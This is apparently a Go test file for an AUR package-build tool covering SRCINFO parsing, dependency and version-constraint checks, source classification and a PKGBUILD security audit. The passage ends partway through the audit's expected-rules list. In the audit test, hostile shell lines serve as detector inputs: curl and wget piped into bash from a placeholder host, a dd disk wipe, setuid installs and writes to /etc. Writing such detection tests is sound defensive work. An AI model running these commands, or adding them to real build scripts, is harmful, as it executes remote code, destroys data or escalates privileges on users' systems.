package aurbuild_test

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"sort"
	"strings"
	"testing"
	"time"

	"pscku/internal/app"
	"pscku/internal/aur"
	"pscku/internal/aurbuild"
	"pscku/internal/aurgit"
	"pscku/internal/aurreview"
	"pscku/internal/buildsandbox"
	"pscku/internal/version"
)

func v02ContractParseSRCINFO(t *testing.T, text string) *aurbuild.SRCINFO {
	t.Helper()
	info, err := aurbuild.ParseSRCINFO(strings.NewReader(text))
	if err != nil {
		t.Fatalf("ParseSRCINFO() error = %v", err)
	}
	return info
}

func v02ContractExtract(t *testing.T, info *aurbuild.SRCINFO, arch string) []aurbuild.Dependency {
	t.Helper()
	got, err := aurbuild.ExtractBuildDependencies(info, arch)
	if err != nil {
		t.Fatalf("ExtractBuildDependencies(arch=%q) error = %v", arch, err)
	}
	return got
}

func TestV02ContractExtractBuildDependenciesArchAndRuntimeFields(t *testing.T) {
	info := v02ContractParseSRCINFO(t, `pkgbase = v02base
pkgver = 1
pkgrel = 1
depends = runtime-base
depends_x86_64 = runtime-x86-base
optdepends = opt-base
provides = virtual-base
makedepends = common-build
makedepends_x86_64 = base-x86-build
makedepends_aarch64 = base-arm-build
makedepends_amd64 = base-alias-amd64-build
makedepends_arm64 = base-alias-arm64-build
checkdepends = common-check
checkdepends_x86_64 = base-x86-check
checkdepends_aarch64 = base-arm-check
pkgname = v02pkg
depends = runtime-pkg
makedepends = pkg-build
makedepends_x86_64 = pkg-x86-build
makedepends_aarch64 = pkg-arm-build
checkdepends_aarch64 = pkg-arm-check
pkgname = v02pkg2
makedepends = pkg2-build
`)

	x86Want := []aurbuild.Dependency{
		{Name: "base-x86-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02base"},
		{Name: "common-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02base"},
		{Name: "pkg-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg"},
		{Name: "pkg-x86-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg"},
		{Name: "pkg2-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg2"},
		{Name: "base-x86-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02base"},
		{Name: "common-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02base"},
	}
	for _, arch := range []string{"x86_64", "amd64"} {
		t.Run("x86_alias_"+arch, func(t *testing.T) {
			got := v02ContractExtract(t, info, arch)
			if !reflect.DeepEqual(got, x86Want) {
				t.Fatalf("arch %q dependencies mismatch\n got: %#v\nwant: %#v", arch, got, x86Want)
			}
			again := v02ContractExtract(t, info, arch)
			if !reflect.DeepEqual(got, again) {
				t.Fatalf("arch %q extraction is not deterministic:\n first: %#v\nsecond: %#v", arch, got, again)
			}
		})
	}

	armWant := []aurbuild.Dependency{
		{Name: "base-arm-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02base"},
		{Name: "common-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02base"},
		{Name: "pkg-arm-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg"},
		{Name: "pkg-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg"},
		{Name: "pkg2-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg2"},
		{Name: "base-arm-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02base"},
		{Name: "common-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02base"},
		{Name: "pkg-arm-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02pkg"},
	}
	for _, arch := range []string{"aarch64", "arm64"} {
		t.Run("arm_alias_"+arch, func(t *testing.T) {
			got := v02ContractExtract(t, info, arch)
			if !reflect.DeepEqual(got, armWant) {
				t.Fatalf("arch %q dependencies mismatch\n got: %#v\nwant: %#v", arch, got, armWant)
			}
		})
	}

	noArchWant := []aurbuild.Dependency{
		{Name: "common-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02base"},
		{Name: "pkg-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg"},
		{Name: "pkg2-build", Kind: aurbuild.DependencyBuild, DeclaringPackage: "v02pkg2"},
		{Name: "common-check", Kind: aurbuild.DependencyCheck, DeclaringPackage: "v02base"},
	}
	if got := v02ContractExtract(t, info, ""); !reflect.DeepEqual(got, noArchWant) {
		t.Fatalf("empty arch dependencies mismatch\n got: %#v\nwant: %#v", got, noArchWant)
	}

	for _, dep := range append(append([]aurbuild.Dependency(nil), x86Want...), append(armWant, noArchWant...)...) {
		switch dep.Name {
		case "runtime-base", "runtime-x86-base", "runtime-pkg", "opt-base",
			"base-alias-amd64-build", "base-alias-arm64-build":
			t.Fatalf("non-selected dependency %q leaked into result %#v", dep.Name, dep)
		}
	}
}

func TestV02ContractExtractBuildDependenciesConflictsDuplicatesOrdering(t *testing.T) {
	info := &aurbuild.SRCINFO{
		Pkgbase: "zbase",
		MakeDepends: []string{
			"dup>=1",
			"dup>=1",
			"conflict>=2",
			"conflict<2",
			"solo",
			"solo",
		},
		CheckDepends: []string{"dup>=1", "check-only>0"},
		Unknown: map[string][]string{
			"makedepends_x86_64":  {"dup>=1", "arch-only<=1", "conflict>=2"},
			"makedepends_aarch64": {"ignored-arm"},
		},
		Packages: []aurbuild.Package{
			{
				Name:        "abase",
				MakeDepends: []string{"conflict<2", "same-name"},
				Unknown: map[string][]string{
					"makedepends_x86_64": {"same-name", "arch-only<=1"},
				},
			},
			{
				Name:         "zbase",
				MakeDepends:  []string{"conflict<2", "pkg-local=1"},
				CheckDepends: []string{"dup>=1"},
			},
		},
	}

	wantX86 := []aurbuild.Dependency{
		{Name: "arch-only", Constraint: "<=1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "abase"},
		{Name: "conflict", Constraint: "<2", Kind: aurbuild.DependencyBuild, DeclaringPackage: "abase"},
		{Name: "same-name", Kind: aurbuild.DependencyBuild, DeclaringPackage: "abase"},
		{Name: "arch-only", Constraint: "<=1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "conflict", Constraint: "<2", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "conflict", Constraint: ">=2", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "dup", Constraint: ">=1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "pkg-local", Constraint: "=1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "solo", Kind: aurbuild.DependencyBuild, DeclaringPackage: "zbase"},
		{Name: "check-only", Constraint: ">0", Kind: aurbuild.DependencyCheck, DeclaringPackage: "zbase"},
		{Name: "dup", Constraint: ">=1", Kind: aurbuild.DependencyCheck, DeclaringPackage: "zbase"},
	}
	got := v02ContractExtract(t, info, "x86_64")
	if !reflect.DeepEqual(got, wantX86) {
		t.Fatalf("x86 dependency union/ordering mismatch\n got: %#v\nwant: %#v", got, wantX86)
	}

	wantNoArch := make([]aurbuild.Dependency, 0, len(wantX86)-1)
	for _, dep := range wantX86 {
		if dep.Name != "arch-only" {
			wantNoArch = append(wantNoArch, dep)
		}
	}
	if gotNoArch := v02ContractExtract(t, info, ""); !reflect.DeepEqual(gotNoArch, wantNoArch) {
		t.Fatalf("empty-arch dependency union/ordering mismatch\n got: %#v\nwant: %#v", gotNoArch, wantNoArch)
	}
}

func TestV02ContractExtractBuildDependenciesConstraintAndArchEdges(t *testing.T) {
	valid := &aurbuild.SRCINFO{
		Pkgbase: "edge",
		MakeDepends: []string{
			"Upper.Name+_@1>=1:2.3-4",
			"tilde<1.0~rc1",
			"bare-version=0:1.2-3.4",
			"hyphen-name>1.0-alpha.1",
			"pkg<=1.0_beta+2",
		},
	}
	got := v02ContractExtract(t, valid, "")
	want := []aurbuild.Dependency{
		{Name: "Upper.Name+_@1", Constraint: ">=1:2.3-4", Kind: aurbuild.DependencyBuild, DeclaringPackage: "edge"},
		{Name: "bare-version", Constraint: "=0:1.2-3.4", Kind: aurbuild.DependencyBuild, DeclaringPackage: "edge"},
		{Name: "hyphen-name", Constraint: ">1.0-alpha.1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "edge"},
		{Name: "pkg", Constraint: "<=1.0_beta+2", Kind: aurbuild.DependencyBuild, DeclaringPackage: "edge"},
		{Name: "tilde", Constraint: "<1.0~rc1", Kind: aurbuild.DependencyBuild, DeclaringPackage: "edge"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("valid edge dependency mismatch\n got: %#v\nwant: %#v", got, want)
	}

	invalidDeps := []string{
		"=1.0",
		">=1.0",
		"pkg>=1:2:3",
		"pkg=1.0$",
		"pkg>=1.0\r",
		"pkg<=1.0\xff",
		"pkg<>1.0",
		"pkg>=1.0=2",
		"pkg=1.0 ",
	}
	for _, raw := range invalidDeps {
		t.Run("invalid_dep_"+raw, func(t *testing.T) {
			info := &aurbuild.SRCINFO{Pkgbase: "edge", CheckDepends: []string{raw}}
			got, err := aurbuild.ExtractBuildDependencies(info, "")
			if err == nil {
				t.Fatalf("ExtractBuildDependencies(%q) succeeded with %#v, want error", raw, got)
			}
			if got != nil {
				t.Fatalf("ExtractBuildDependencies(%q) returned %#v alongside error, want nil", raw, got)
			}
		})
	}

	info := &aurbuild.SRCINFO{Pkgbase: "edge", Unknown: map[string][]string{
		"makedepends_x86_64": {"valid"},
	}}
	for _, arch := range []string{"native", "any", "linux/amd64", "amd64\t", "ARM64", "AARCH64", "x86_64,amd64", "armv8"} {
		t.Run("invalid_arch_"+arch, func(t *testing.T) {
			if got, err := aurbuild.ExtractBuildDependencies(info, arch); err == nil {
				t.Fatalf("ExtractBuildDependencies(arch=%q) succeeded with %#v, want error", arch, got)
			}
		})
	}
	if got, err := aurbuild.ExtractBuildDependencies(nil, "native"); err == nil || got != nil {
		t.Fatalf("ExtractBuildDependencies(nil, native) = (%#v, %v), want (nil, error)", got, err)
	}
}

func TestV02ContractVersionConstraintComparisonEdges(t *testing.T) {
	t.Run("constraints_parse", func(t *testing.T) {
		cases := []struct {
			in      string
			wantOp  string
			wantVer string
		}{
			{"1.2.3", "=", "1.2.3"},
			{"=1.2.3", "=", "1.2.3"},
			{">=1:2.3-4", ">=", "1:2.3-4"},
			{"<=0:1.0~rc1", "<=", "0:1.0~rc1"},
			{">1.0.beta", ">", "1.0.beta"},
			{"<2.0beta10", "<", "2.0beta10"},
			{"=1.0_1+git", "=", "1.0_1+git"},
		}
		for _, tc := range cases {
			op, bound, err := version.ParseConstraint(tc.in)
			if err != nil {
				t.Fatalf("ParseConstraint(%q) error = %v", tc.in, err)
			}
			if op != tc.wantOp || bound != tc.wantVer {
				t.Fatalf("ParseConstraint(%q) = (%q, %q), want (%q, %q)", tc.in, op, bound, tc.wantOp, tc.wantVer)
			}
		}
		for _, invalid := range []string{"1.0::2", "1.0:", ":", "10:1.0:", ">=1.0\x00"} {
			if op, bound, err := version.ParseConstraint(invalid); err == nil {
				t.Fatalf("ParseConstraint(%q) = (%q, %q), want error", invalid, op, bound)
			}
		}
	})

	t.Run("compare_numeric_lexical_epoch_pkgrel", func(t *testing.T) {
		cases := []struct {
			a, b string
			want int
		}{
			{"1.10", "1.2", 1},
			{"1.02", "1.2", 0},
			{"1.0beta2", "1.0beta10", -1},
			{"1.0alpha", "1.0beta", -1},
			{"1.0beta", "1.0beta1", -1},
			{"1.0beta1", "1.0", -1},
			{"1.0", "1.0beta1", 1},
			{"10:0.1", "2:9.9", 1},
			{"1:1.0-1", "1:1.0-10", -1},
			{"1.0-9", "1.0-10", -1},
			{"1.0-1", "1.0", 0},
			{"1.0rc1", "1.0beta2", 1},
			{"1.0a2", "1.0a10", -1},
			{"1.0Z", "1.0a", -1},
		}
		for _, tc := range cases {
			if got := version.Compare(tc.a, tc.b); got != tc.want {
				t.Errorf("Compare(%q, %q) = %d, want %d", tc.a, tc.b, got, tc.want)
			}
			if got := version.Compare(tc.b, tc.a); got != -tc.want {
				t.Errorf("Compare(%q, %q) = %d, want %d", tc.b, tc.a, got, -tc.want)
			}
		}
	})

	t.Run("check_constraints_all_ops", func(t *testing.T) {
		cases := []struct {
			version    string
			constraint string
			want       bool
		}{
			{"1.10-1", "=1.10", true},
			{"1.9", ">=1.10", false},
			{"1.10", ">1.9", true},
			{"1.10", "<1.2", false},
			{"1.2", "<1.10", true},
			{"2:0.1-1", ">=1:9.9", true},
			{"1:1.0-2", "<=1:1.0-2", true},
			{"1:1.0-2", ">1:1.0-2", false},
			{"1:1.0-2", "<1:1.0-3", true},
			{"1.0beta2", ">=1.0alpha9", true},
			{"1.0beta10", ">1.0beta2", true},
			{"1.0beta2", "=1.0beta02", true},
			{"1.0beta", "<1.0beta1", true},
			{"1.0-5", "=1.0", true},
			{"1.0-5", "=1.0-05", true},
			{"1.0beta2", "1.0beta2", true},
			{"1.0beta2", "1.0beta3", false},
		}
		for _, tc := range cases {
			got, err := version.CheckConstraint(tc.version, tc.constraint)
			if err != nil {
				t.Fatalf("CheckConstraint(%q, %q) error = %v", tc.version, tc.constraint, err)
			}
			if got != tc.want {
				t.Fatalf("CheckConstraint(%q, %q) = %v, want %v", tc.version, tc.constraint, got, tc.want)
			}
		}
		for _, tc := range []struct {
			version    string
			constraint string
		}{
			{"1.0:2", "=1.0"},
			{"1.0", ">=1:2:3"},
		} {
			if got, err := version.CheckConstraint(tc.version, tc.constraint); err == nil {
				t.Fatalf("CheckConstraint(%q, %q) = %v, want error", tc.version, tc.constraint, got)
			}
		}
	})
}

func TestV02ContractProvidesMatchingAndUnmetDiagnostics(t *testing.T) {
	installed := []buildsandbox.InstalledPackage{
		{Name: "alpha", Version: "1.10-1"},
		{Name: "beta", Version: "2.0beta2", Provides: []buildsandbox.Provide{
			{Name: "virt", Version: "3.0beta10"},
			{Name: "alias", Version: "1.2-1"},
			{Name: "bare"},
		}},
		{Name: "gamma", Version: "9", Provides: []buildsandbox.Provide{
			{Name: "virt", Version: "1.0"},
			{Name: "unversioned-only"},
		}},
	}

	satisfied := []buildsandbox.Requirement{
		{Name: "alpha", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: "=1.10", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: "=1.10-1", Kind: "check", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: ">=1.9", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: "<=1.10-1", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: ">1.9", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alpha", Constraint: "<1.11", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "virt", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "virt", Constraint: ">=3.0beta2", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "virt", Constraint: "<=3.0beta10", Kind: "check", DeclaringPackage: "satisfied"},
		{Name: "alias", Constraint: "=1.2", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "alias", Constraint: "<=1.2-1", Kind: "build", DeclaringPackage: "satisfied"},
		{Name: "bare", Kind: "check", DeclaringPackage: "satisfied"},
		{Name: "unversioned-only", Kind: "check", DeclaringPackage: "satisfied"},
		{Name: "gamma", Constraint: ">=9", Kind: "build", DeclaringPackage: "satisfied"},
	}
	if got := buildsandbox.FindUnmetDependencies(installed, satisfied); len(got) != 0 {
		t.Fatalf("FindUnmetDependencies() = %#v, want all requirements satisfied", got)
	}

	reqs := []buildsandbox.Requirement{
		{Name: "zz-missing", Kind: "check", DeclaringPackage: "pkg-b"},
		{Name: "alpha", Constraint: "<1.10", Kind: "build", DeclaringPackage: "pkg-b"},
		{Name: "alpha", Constraint: "<1.10", Kind: "build", DeclaringPackage: "pkg-b"},
		{Name: "alpha", Constraint: ">1.10-1", Kind: "build", DeclaringPackage: "pkg-b"},
		{Name: "alpha", Constraint: ">=1.11", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "alpha", Constraint: ">=1.9", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "bare", Constraint: ">=1", Kind: "check", DeclaringPackage: "pkg-a"},
		{Name: "virt", Constraint: ">3.0beta10", Kind: "check", DeclaringPackage: "pkg-a"},
		{Name: "virt", Constraint: "<1.0", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "missing", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "missing", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "alpha", Constraint: ">>1", Kind: "check", DeclaringPackage: "pkg-b"},
		{Name: "not-installed", Constraint: ">=1", Kind: "build", DeclaringPackage: "pkg-a"},
		{Name: "gamma", Constraint: ">=2:1", Kind: "build", DeclaringPackage: "pkg-b"},
	}
	want := []buildsandbox.UnmetDependency{
		{Name: "alpha", Constraint: ">=1.11", Kind: "build", DeclaringPackage: "pkg-a", Reason: "version_unmet"},
		{Name: "missing", Constraint: "", Kind: "build", DeclaringPackage: "pkg-a", Reason: "missing"},
		{Name: "not-installed", Constraint: ">=1", Kind: "build", DeclaringPackage: "pkg-a", Reason: "missing"},
		{Name: "virt", Constraint: "<1.0", Kind: "build", DeclaringPackage: "pkg-a", Reason: "version_unmet"},
		{Name: "alpha", Constraint: "<1.10", Kind: "build", DeclaringPackage: "pkg-b", Reason: "version_unmet"},
		{Name: "alpha", Constraint: ">1.10-1", Kind: "build", DeclaringPackage: "pkg-b", Reason: "version_unmet"},
		{Name: "gamma", Constraint: ">=2:1", Kind: "build", DeclaringPackage: "pkg-b", Reason: "version_unmet"},
		{Name: "bare", Constraint: ">=1", Kind: "check", DeclaringPackage: "pkg-a", Reason: "version_unmet"},
		{Name: "virt", Constraint: ">3.0beta10", Kind: "check", DeclaringPackage: "pkg-a", Reason: "version_unmet"},
		{Name: "alpha", Constraint: ">>1", Kind: "check", DeclaringPackage: "pkg-b", Reason: "invalid_version"},
		{Name: "zz-missing", Constraint: "", Kind: "check", DeclaringPackage: "pkg-b", Reason: "missing"},
	}
	got := buildsandbox.FindUnmetDependencies(installed, reqs)
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("FindUnmetDependencies() mismatch\n got: %#v\nwant: %#v", got, want)
	}

	reversed := make([]buildsandbox.Requirement, len(reqs))
	for i := range reqs {
		reversed[i] = reqs[len(reqs)-1-i]
	}
	if again := buildsandbox.FindUnmetDependencies(installed, reversed); !reflect.DeepEqual(again, want) {
		t.Fatalf("FindUnmetDependencies() is order-dependent\n got: %#v\nwant: %#v", again, want)
	}

	if gotNil := buildsandbox.FindUnmetDependencies(nil, nil); len(gotNil) != 0 {
		t.Fatalf("FindUnmetDependencies(nil, nil) = %#v, want empty", gotNil)
	}
	gotNilInstalled := buildsandbox.FindUnmetDependencies(nil, []buildsandbox.Requirement{
		{Name: "foo", Kind: "build", DeclaringPackage: "base"},
		{Name: "bar", Constraint: ">=1", Kind: "check", DeclaringPackage: "base"},
	})
	wantNilInstalled := []buildsandbox.UnmetDependency{
		{Name: "foo", Kind: "build", DeclaringPackage: "base", Reason: "missing"},
		{Name: "bar", Constraint: ">=1", Kind: "check", DeclaringPackage: "base", Reason: "missing"},
	}
	if len(gotNilInstalled) != 2 ||
		gotNilInstalled[0] != wantNilInstalled[0] ||
		gotNilInstalled[1] != wantNilInstalled[1] {
		t.Fatalf("FindUnmetDependencies(nil, reqs) = %#v, want %#v", gotNilInstalled, wantNilInstalled)
	}
}

func TestV02ContractParseSRCINFOAdversarialSectionsAndMalformed(t *testing.T) {
	src := "# leading comment = ignored\n" +
		"pkgbase = first\n" +
		"pkgbase = second\n" +
		"pkgver = 1\n" +
		"pkgrel = 2\n" +
		"epoch = 3\n" +
		"makedepends = base-a\n" +
		"makedepends = base-a\n" +
		"unknown_var = one=two=three\n" +
		"makedepends_x86_64 = base-x86\n" +
		"pkgname = dup\n" +
		"depends = pkg-a\n" +
		"custom_pkg_key = pkg-one\n" +
		"pkgname = dup\n" +
		"depends = pkg-b\n" +
		"custom_pkg_key = pkg-two\n"
	info := v02ContractParseSRCINFO(t, src)
	if info.Pkgbase != "second" || info.Pkgver != "1" || info.Pkgrel != "2" || info.Epoch != "3" {
		t.Fatalf("duplicate/base fields = %+v", info)
	}
	if want := []string{"base-a", "base-a"}; !reflect.DeepEqual(info.MakeDepends, want) {
		t.Fatalf("base MakeDepends = %#v, want %#v", info.MakeDepends, want)
	}
	if want := []string{"one=two=three"}; !reflect.DeepEqual(info.Unknown["unknown_var"], want) {
		t.Fatalf("Unknown[unknown_var] = %#v, want %#v", info.Unknown["unknown_var"], want)
	}
	if want := []string{"base-x86"}; !reflect.DeepEqual(info.Unknown["makedepends_x86_64"], want) {
		t.Fatalf("Unknown[makedepends_x86_64] = %#v, want %#v", info.Unknown["makedepends_x86_64"], want)
	}
	if len(info.Packages) != 2 {
		t.Fatalf("duplicate pkgname sections = %#v, want 2 packages", info.Packages)
	}
	for i, wantDep := range []string{"pkg-a", "pkg-b"} {
		pkg := info.Packages[i]
		if pkg.Name != "dup" || !reflect.DeepEqual(pkg.Depends, []string{wantDep}) {
			t.Fatalf("Packages[%d] = %+v, want name dup depends %q", i, pkg, wantDep)
		}
		wantKey := []string{"pkg-one", "pkg-two"}[i]
		if !reflect.DeepEqual(pkg.Unknown["custom_pkg_key"], []string{wantKey}) {
			t.Fatalf("Packages[%d].Unknown[custom_pkg_key] = %#v, want %q", i, pkg.Unknown["custom_pkg_key"], wantKey)
		}
	}

	malformed := []struct {
		name    string
		src     string
		wantSub string
	}{
		{"missing_equals_line_2", "pkgbase = x\nbroken\n", "line 2"},
		{"missing_equals_after_blank", "\n# c\n  not-a-pair\n", "line 3"},
		{"empty_key_with_whitespace", "pkgbase = x\n   = value\n", "line 2"},
		{"empty_key_tab", "pkgbase = x\n\t= value\n", "line 2"},
	}
	for _, tc := range malformed {
		t.Run(tc.name, func(t *testing.T) {
			if got, err := aurbuild.ParseSRCINFO(strings.NewReader(tc.src)); err == nil {
				t.Fatalf("ParseSRCINFO(%q) succeeded with %+v, want error", tc.src, got)
			} else if !strings.Contains(err.Error(), tc.wantSub) {
				t.Fatalf("ParseSRCINFO(%q) error = %v, want substring %q", tc.src, err, tc.wantSub)
			}
		})
	}

	if got, err := aurbuild.ParseSRCINFO(bytes.NewReader(nil)); err != nil || got == nil || len(got.Packages) != 0 {
		t.Fatalf("ParseSRCINFO(empty) = (%+v, %v), want non-nil empty SRCINFO", got, err)
	}
}

func TestV02ContractRiskFactsBoundariesAndEmptyInputs(t *testing.T) {
	if got := aurbuild.RiskFactsFromSRCINFO(&aurbuild.SRCINFO{}); !reflect.DeepEqual(got, aurbuild.RiskFacts{}) {
		t.Fatalf("RiskFactsFromSRCINFO(empty) = %#v, want zero value", got)
	}
	if got := aurbuild.RiskFactsFromSRCINFO(&aurbuild.SRCINFO{Packages: []aurbuild.Package{{}}}); !reflect.DeepEqual(got, aurbuild.RiskFacts{}) {
		t.Fatalf("RiskFactsFromSRCINFO(empty package) = %#v, want zero value", got)
	}

	valid64 := strings.Repeat("a", 64)
	invalid65 := strings.Repeat("b", 65)
	unknown := &aurbuild.SRCINFO{
		Pkgbase: "base",
		Unknown: map[string][]string{
			"source":                {"https://example.invalid/base.tar.gz"},
			"source_" + valid64:     {"https://example.invalid/len64.tar.gz"},
			"source_" + invalid65:   {"https://example.invalid/len65.tar.gz"},
			"sha256sums_A-z_09":     {"hash-a"},
			"sha512sums_" + valid64: {"hash-b"},
			"md5sums_" + invalid65:  {"hash-too-long"},
			"source_bad.dot":        {"bad-dot"},
			"validpgpkeys_x86_64":   {"ABCDEF"},
			"install_aarch64":       {"install.sh"},
			"changelog_v2":          {"CHANGELOG"},
		},
		Packages: []aurbuild.Package{
			{
				Name: "pkg",
				Unknown: map[string][]string{
					"source_aarch64": {"https://example.invalid/arm.tar.gz?token=secret#frag"},
				},
			},
		},
	}
	facts := aurbuild.RiskFactsFromSRCINFO(unknown)
	gotSourceKeys := map[string]string{}
	for _, src := range facts.Sources {
		gotSourceKeys[src.Package+"|"+src.Key] = src.Value
	}
	wantSourceKeys := map[string]string{
		"base|source":            "https://example.invalid/base.tar.gz",
		"base|source_" + valid64: "https://example.invalid/len64.tar.gz",
		"pkg|source_aarch64":     "https://example.invalid/arm.tar.gz?token=secret#frag",
	}
	if !reflect.DeepEqual(gotSourceKeys, wantSourceKeys) {
		t.Fatalf("Sources mismatch\n got: %#v\nwant: %#v", gotSourceKeys, wantSourceKeys)
	}
	gotChecksumKeys := map[string]string{}
	for _, c := range facts.Checksums {
		gotChecksumKeys[c.Key] = c.Algorithm + "|" + c.Architecture
	}
	wantChecksumKeys := map[string]string{
		"sha256sums_A-z_09":     "sha256|A-z_09",
		"sha512sums_" + valid64: "sha512|" + valid64,
	}
	if !reflect.DeepEqual(gotChecksumKeys, wantChecksumKeys) {
		t.Fatalf("Checksums mismatch\n got: %#v\nwant: %#v", gotChecksumKeys, wantChecksumKeys)
	}
	wantUnknown := []string{
		"changelog_v2",
		"install_aarch64",
		"md5sums_" + invalid65,
		"source_bad.dot",
		"source_" + invalid65,
		"validpgpkeys_x86_64",
	}
	if !reflect.DeepEqual(facts.UnknownKeys, wantUnknown) {
		t.Fatalf("UnknownKeys = %#v, want %#v", facts.UnknownKeys, wantUnknown)
	}
	if len(facts.ValidPGPKeys) != 0 || len(facts.InstallScripts) != 0 || len(facts.Changelog) != 0 {
		t.Fatalf("unexpected non-source risk fields: %#v", facts)
	}
	if again := aurbuild.RiskFactsFromSRCINFO(unknown); !reflect.DeepEqual(facts, again) {
		t.Fatalf("RiskFactsFromSRCINFO not deterministic:\n first: %#v\nsecond: %#v", facts, again)
	}
}

func TestV02ContractClassifySourceBoundaries(t *testing.T) {
	cases := []struct {
		raw      string
		kind     string
		scheme   string
		host     string
		path     string
		hasUser  bool
		hasQuery bool
		hasFrag  bool
	}{
		{
			raw:      "name::git+ssh://git@Host.Example:2222/repo.git?ref=tag#frag",
			kind:     aurbuild.SourceKindVCS,
			scheme:   "git+ssh",
			host:     "Host.Example:2222",
			path:     "/repo.git",
			hasUser:  true,
			hasQuery: true,
			hasFrag:  true,
		},
		{
			raw:     "GIT+HTTPS://User@Example.COM/Repo",
			kind:    aurbuild.SourceKindVCS,
			scheme:  "git+https",
			host:    "Example.COM",
			path:    "/Repo",
			hasUser: true,
		},
		{
			raw:      "hg+ssh://hg@host/repo?x=1#y",
			kind:     aurbuild.SourceKindVCS,
			scheme:   "hg+ssh",
			host:     "host",
			path:     "/repo",
			hasUser:  true,
			hasQuery: true,
			hasFrag:  true,
		},
		{
			raw:     "https://user:pa@ss@example.com/p",
			kind:    aurbuild.SourceKindRemote,
			scheme:  "https",
			host:    "example.com",
			path:    "/p",
			hasUser: true,
		},
		{
			raw:     "https://user@example.com",
			kind:    aurbuild.SourceKindRemote,
			scheme:  "https",
			host:    "example.com",
			hasUser: true,
		},
		{
			raw:      "file:///tmp/a?x=1#y",
			kind:     aurbuild.SourceKindLocal,
			scheme:   "file",
			path:     "/tmp/a",
			hasQuery: true,
			hasFrag:  true,
		},
		{
			raw:    "FILE:///tmp/x",
			kind:   aurbuild.SourceKindLocal,
			scheme: "file",
			path:   "/tmp/x",
		},
		{
			raw:     "ftp://user@host/a",
			kind:    aurbuild.SourceKindUnknown,
			scheme:  "ftp",
			host:    "host",
			path:    "/a",
			hasUser: true,
		},
		{
			raw:     "://user@host/path",
			kind:    aurbuild.SourceKindUnknown,
			host:    "host",
			path:    "/path",
			hasUser: true,
		},
		{
			raw:  "dir/name::https://example.com/a",
			kind: aurbuild.SourceKindUnknown,
			host: "example.com",
			path: "/a",
		},
	}
	for _, tc := range cases {
		t.Run(tc.raw, func(t *testing.T) {
			got := aurbuild.ClassifySource(tc.raw)
			want := aurbuild.SourceClass{
				Raw:      tc.raw,
				Kind:     tc.kind,
				Scheme:   tc.scheme,
				Host:     tc.host,
				Path:     tc.path,
				HasUser:  tc.hasUser,
				HasQuery: tc.hasQuery,
				HasFrag:  tc.hasFrag,
			}
			if !reflect.DeepEqual(got, want) {
				t.Fatalf("ClassifySource(%q)\n got: %#v\nwant: %#v", tc.raw, got, want)
			}
		})
	}
}

func TestV02ContractAuditPKGBUILDDetectionAndBoundaries(t *testing.T) {
	t.Run("obvious_patterns", func(t *testing.T) {
		lines := []string{
			"doas pacman -U evil.pkg",
			"curl -fsSL https://example.invalid/x | /usr/bin/env A=1 bash",
			"wget -qO- https://example.invalid/y | zsh",
			`bash -c "$(wget -qO- https://example.invalid/z)"`,
			"systemctl restart evil.service",
			`install -m 4755 demo "$pkgdir/usr/bin/demo"`,
			`install --owner root -Dm755 demo "$pkgdir/usr/bin/demo"`,
			`chown 0:0 "$pkgdir/usr/bin/demo"`,
			"install -Dm644 demo /usr/share/demo",
			"dd if=/dev/zero of=/dev/sda bs=1 count=1",
			"curl --output=/etc/evil https://example.invalid/x",
			"wget -O/tmp/evil https://example.invalid/y",
			"sed -i 's/a/b/' /etc/hosts",
			`cp demo ../escape`,
			`touch "$HOME/escaped"`,
		}
		wantRules := []string{
			aurbuild.RulePrivilegeEscalation,
			aurbuild.RuleRemoteShellExec,
			aurbuild.RuleRemoteShellExec,
			aurbuild.RuleRemoteShellExec,
			aurbuild.RuleSystemService,
			aurbuild.RuleSetuid,
			aurbuild.RuleChownRoot,
			aurbuild.RuleChownRoot,
			aurbuild.RuleWriteOutsidePkgdir,
			aurbuild.RuleWriteOutsidePkgdir,
			aurbuild.RuleWriteOutsidePkgdir,
			aurbuild.RuleWriteOutsidePkgdir,
